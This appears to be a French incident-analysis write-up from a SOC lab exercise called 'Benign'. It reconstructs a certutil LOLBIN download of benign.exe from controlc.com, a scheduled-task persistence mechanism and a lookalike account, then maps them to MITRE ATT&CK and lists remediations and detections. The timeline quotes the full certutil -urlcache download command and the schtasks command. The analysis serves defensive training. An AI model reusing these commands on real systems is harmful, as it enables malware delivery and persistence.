# Benign — 2. Conclusion : LOLBIN et persistance au service RH

L'alerte IDS est un **vrai positif**. Sur le poste **`HR_01`**, l'utilisateur **`haroon`** a utilisé **`certutil.exe`**, un binaire Windows légitime, pour télécharger `benign.exe` depuis le site de partage **`controlc.com`**. L'analyse révèle aussi un **compte usurpateur** (`Amel1a`) et une **tâche planifiée suspecte** créée par `Chris.fort` sur `HR_02`.

```text
certutil -urlcache (HR_01, haroon) ─► benign.exe depuis controlc.com
schtasks /create OfficUpdater (HR_02, Chris.fort) ─► update.exe au démarrage
```

---

## 1. La chronologie

| # | Date | Poste / compte | Ce qui s'est passé |
|:-:|:--|:--|:--|
| 1 | 2022-03-04 10:38:28 | `HR_01` / `haroon` | **`certutil.exe -urlcache -f - https://controlc.com/e4d11035 benign.exe`** : téléchargement du payload |
| 2 | 2022-03-06 14:23:40 | `HR_02` / `Chris.fort` | **`schtasks /create /tn OfficUpdater`** lance `C:\Users\Chris.fort\AppData\Local\Temp\update.exe` à chaque démarrage |
| 3 | Mars 2022 | `Amel1a` | Compte imitant `Amelia`, vu **une seule fois** dans les logs |

---

## 2. Les indicateurs de compromission

| Type | Valeur |
|:--|:--|
| **Postes** | `HR_01`, `HR_02` |
| **Comptes** | `haroon` (téléchargement), `Chris.fort` (tâche planifiée), `Amel1a` (compte usurpateur) |
| **URL** | `hxxps://controlc[.]com/e4d11035` |
| **Fichiers** | `benign.exe`, `C:\Users\Chris.fort\AppData\Local\Temp\update.exe` |
| **Tâche planifiée** | `OfficUpdater` (`/sc onstart`) |
| **LOLBIN** | `certutil.exe -urlcache -f` |

---

## 3. Les techniques MITRE ATT&CK

| Phase | Technique | Identifiant |
|:--|:--|:--|
| Commande et contrôle | Transfert d'outils depuis l'extérieur (certutil) | T1105 |
| Évasion | Exécution via un binaire système (LOLBIN) | T1218 |
| Commande et contrôle | Service web (site de partage) | T1102 |
| Persistance | Tâche planifiée | T1053.005 |
| Évasion | Masquerading : nom de tâche trompeur | T1036.004 |
| Persistance | Création ou usurpation de compte | T1136 |

---

## 4. Recommandations

| Mesure | Objectif |
|:--|:--|
| **Isoler** `HR_01` et `HR_02` | Stopper la compromission |
| Supprimer `benign.exe`, `update.exe` et la tâche `OfficUpdater` | Éliminer le payload et la persistance |
| **Désactiver** et enquêter sur le compte `Amel1a` | Comprendre qui l'a créé et quand |
| Réinitialiser les mots de passe de `haroon` et `Chris.fort` | Comptes potentiellement compromis |
| Bloquer `controlc.com` et les sites de partage de texte non utilisés | Couper le canal de livraison |
| Créer une règle de détection sur `certutil.exe` avec `-urlcache` ou une URL | Détecter les prochains usages de ce LOLBIN |
| Alerter sur les `schtasks /create` pointant vers `AppData\…\Temp` | Détecter la persistance |

---

> [!TIP]
> **À retenir**
> - Les **LOLBINs** (`certutil`, `bitsadmin`, `mshta`…) sont légitimes : on les détecte par leurs **arguments**, pas par leur nom.
> - Un compte quasi identique à un compte existant (`Amel1a` / `Amelia`) est un signal fort : `rare` le révèle immédiatement.
> - Une tâche planifiée qui lance un exécutable depuis **`Temp`** au démarrage est presque toujours malveillante.
